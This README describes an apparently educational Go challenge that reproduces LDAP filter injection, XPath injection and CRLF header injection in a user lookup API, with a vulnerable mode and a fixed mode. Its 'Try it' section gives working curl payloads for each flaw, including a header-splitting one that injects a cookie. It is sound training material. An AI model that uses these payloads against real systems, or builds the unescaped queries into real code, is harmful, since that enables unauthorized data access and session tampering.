# LDAP, XPath and Header Injection

This challenge reproduces three injection flaws in a user lookup API: an LDAP search filter and an XPath query built from request parameters, and a request header reflected into an outgoing response header.

## How to run it

```bash
go run main.go serve
```

## Endpoints

- `GET /ldap/users?uid=alice` — looks the user up with the filter `(&(objectClass=person)(uid=<uid>))`
- `GET /xpath/users?name=alice` — looks the user up with the XPath `//user[name='<name>']`
- `GET /track` — reflects the `X-Request-Id` request header into the `X-Request-Id` response header

## Modes

The server supports two modes, toggled with the `--vulnerable` flag on the `serve` command (defaults to `true`):

```bash
# vulnerable: values concatenated as is, parser errors returned, request id URL-decoded and written raw
go run main.go serve --vulnerable=true

# fixed: LDAP values escaped, XPath name validated, request id restricted to safe characters
go run main.go serve --vulnerable=false
```

## Try it

```bash
curl "http://localhost:8080/ldap/users?uid=*)(uid=*))(|(uid=*"
curl "http://localhost:8080/xpath/users?name=x'%20or%20'1'='1"
curl -i http://localhost:8080/track -H "X-Request-Id: a%0d%0aSet-Cookie:%20injected=1"
```

## Disclaimer

The challenges provided in this repository are designed to be educational and for testing purposes only. Do not attempt to exploit vulnerabilities in systems or APIs without proper authorization. Always ensure that you have the necessary permissions to conduct security testing on any system or application.

---

Learn more about API security at [Cerberauth](https://www.cerberauth.com/)
